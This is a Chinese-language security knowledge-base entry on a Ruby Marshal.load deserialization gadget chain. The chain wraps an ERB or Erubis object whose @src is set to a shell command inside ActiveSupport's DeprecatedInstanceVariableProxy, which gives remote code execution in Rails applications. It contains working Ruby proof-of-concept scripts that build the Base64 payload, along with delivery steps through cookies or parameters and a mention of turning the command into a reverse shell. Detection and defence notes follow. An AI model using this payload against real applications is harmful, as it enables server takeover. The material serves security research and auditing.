---
id: web-generic-ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce
title: Ruby Marshal.load 反序列化通用 gadget：ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy → ERB/Erubis @src 触发 eval
type: scenario
domain: web
path: web/generic
technique: ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce
tags:
- web
- ruby
- rails
- deserialization
- marshal
- gadget
- erb
- erubis
- active-support
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T12:46:09+08:00'
  notes: 已对照原文全文与 2 张图核对：ERB#result 第875行 eval(@src,...)、Erubis result 第65行 eval(@src,...)、DeprecatedInstanceVariableProxy target→@instance.__send__(@method) 与文中源码一致；ERB/Erubis allocate 设 @src、Marshal.dump+Base64 的构造与 PoC 一致；无受影响版本标记（原文未写，未设正确）；无作者/URL/来源。
url: /docs/web/generic/web-generic-ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce/
draft: false
kb_aliases:
- Ruby Marshal 反序列化 RCE
- DeprecatedInstanceVariableProxy gadget
- ERB @src eval
- Erubis @src eval
- Ruby 通用反序列化链
- Marshal.dump ERB 命令执行
---

## 一句话结论

Ruby 应用对不可信数据（会话 cookie、GET/POST 参数等）做 `Marshal.load(Base64.decode64(data))` 时，可用手工构造的 Marshal 对象链触发 RCE：`ERB.allocate` 设 `@src = "%x(...)"`（或 `Erubis::Eruby.allocate` 设 `@src`）提供 eval 执行点，外面包一层 `ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy`（`@instance`=erb、`@method`=:result）——对该代理调用任意方法时经 `method_missing → target → @instance.__send__(@method)` 走到 `ERB#result` 的 `eval(@src)` 执行命令；`Marshal.dump` + Base64 即 payload。

## 原理

- **Rails cookie 反序列化入口**：Rails 会话 cookie 是 `cookie-value + signature` 两部分；解组典型三步：`CGI.unescape(cookie_value) → Base64.decode64 → Marshal.load`。若审计中发现 `Marshal.load(Base64.decode64(data))` 处理 cookie/参数（或签名 secret 可预测/可控），就能反序列化任意 Ruby 对象（示例代码 `user, info = Marshal.load(Base64.decode64(@cookies[:user_data]))`）。
- **执行点一：ERB**：`ERB#result(b=new_toplevel)` 最后一行 `eval(@src, b, (@filename || '(erb)'), @lineno)`（`run` 也调用 result）。`ERB.allocate` 跳过 initialize，再 `instance_variable_set :@src, "%x(命令);"`（设 `@lineno` 可选），调用 `result` 即执行任意 Ruby 代码。
- **执行点二：Erubis**：`Erubis::Eruby` 的 `result(_binding_or_hash=TOPLEVEL_BINDING)` 同样 `eval(@src, _b, ...)`；`Erubis::Eruby.allocate` 后设 `@src`（如 `<%= `命令` %>`）即可。
- **强制调用 result 的代理**：Marshal.load 本身只构造对象，不会主动调 `result`。`ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy < DeprecationProxy` 用于“弃用实例变量”：方法缺失时 `method_missing` 先 `@deprecator.warn(...)`（打印弃用告警，不影响执行）再取 `target = @instance.__send__(@method)`。把 `@instance` 设为 erb、`@method` 设为 `:result`（`@var` 可设 "@result"、`@deprecator` 设为 `ActiveSupport::Deprecation.new`），访问该代理对象的任意方法时就执行 `erb.result` → `eval(@src)`。
- **为何能自动触发**：反序列化后，只要应用对该对象调用任意方法（例如把它当 Hash key 时 Ruby 会调 `hash`、或 Rails 读取/映射会话值时），`method_missing` 就会转发到 `target`。
- **序列化**：`Base64.encode64(Marshal.dump(proxy)).gsub("\n", "")` 得到最终 payload 字符串。
- 该链是“手工构造”的通用 Ruby Marshal gadget，只需 ActiveSupport 已加载（Rails 应用天然满足）。

## 触发条件

- Ruby 应用对不可信字节调用 `Marshal.load`（或可触发反序列化的等价接口），且进程加载了 ActiveSupport（Rails 应用）；
- 攻击者可控被反序列化的数据（未签名 cookie、签名 secret 可预测/可算、用户可控的序列化字段）；
- 反序列化后存在对该对象的任意方法调用（访问该会话值等）以触发 `method_missing`。

## 利用步骤

1. Ruby 侧构造 gadget（以 ERB 为例）：
   ```ruby
   require 'erb'; require 'base64'
   class ActiveSupport; class Deprecation; class DeprecatedInstanceVariableProxy; end; end; end
   erb = ERB.allocate
   erb.instance_variable_set :@src, "%x(id);"
   erb.instance_variable_set :@lineno, 1
   depr = ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.allocate
   depr.instance_variable_set :@instance, erb
   depr.instance_variable_set :@method, :result
   depr.instance_variable_set :@var, "@result"
   depr.instance_variable_set :@deprecator, ActiveSupport::Deprecation.new
   payload = Base64.encode64(Marshal.dump(depr)).gsub("\n", "")
   puts payload
   ```
2. 把 payload 投递到 Marshal.load 的入口（cookie / 参数 / 会话字段）。
3. 应用访问该对象时执行 `%x(...)` 中的命令（可选：写成反弹 shell）。
4. Erubis 变体：`erb = Erubis::Eruby.allocate; erb.instance_variable_set :@src, "<%= `id` %>"`，其余相同。
5. 作为会话整体使用时：`session = {"session_id" => "", "exploit" => proxy}` 再 `Marshal.dump(session)`。

## PoC

```ruby
require 'erb'
require 'base64'

class ActiveSupport
  class Deprecation
    def initialize; @silenced = true; end
    class DeprecatedInstanceVariableProxy; end
  end
end

erb = ERB.allocate
erb.instance_variable_set :@src, "%x(id > /tmp/owned);"
erb.instance_variable_set :@lineno, 1337

depr = ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.allocate
depr.instance_variable_set :@instance, erb
depr.instance_variable_set :@method, :result
depr.instance_variable_set :@var, "@result"
depr.instance_variable_set :@deprecator, ActiveSupport::Deprecation.new

payload = Base64.encode64(Marshal.dump(depr)).gsub("\n", "")
puts payload
# 目标端：Marshal.load(Base64.decode64(payload)) 并访问该对象 → 执行命令
```

## 变体与关联

- 同代理类的其它 gadget：`web-generic-rce-ghes-cve-2024-0200-unsafe-reflection-marshal-cookie-rce`（proxy + `Aqueduct::Worker::Worker#kill_child` 的 `system()` 拼接注入）；`web-generic-rce-rails-activestorage-cve-2019-5420-marshal-messageverifier-deserialization`（MessageVerifier 验签后 `Marshal.load`，只点名了该代理类）。
- 具体产品利用：GitHub Enterprise 2.8.0–2.8.6 的 `_gh_manage` Rack 会话 cookie 默认 secret 伪造见 `web-generic-rce-ghes-rack-session-cookie-default-secret-marshal-deserialization`。
- 其它 Ruby Marshal 通用链：`Gem::Package::TarReader` + `Net::BufferedIO` 等（不依赖 ActiveSupport），或配合 `to_s`/`inspect` 触发。
- 通用规律：反序列化利用 = “构造对象 + 触发方法调用”，与 Java ysoserial、PHP POP 链同构。

## 检测与防御

- 检测：代码审计中 `Marshal.load` 处理 cookie/请求参数；Ruby 进程出现异常 `%x` 调用/`warn` 弃用告警；`Marshal.load` 抛异常。
- 防御：不要对不可信数据 `Marshal.load`（改用 JSON）；必须用时应带 HMAC 签名且 secret 不可预测；升级 Rails、及时轮换 secret；应用进程最小权限运行。
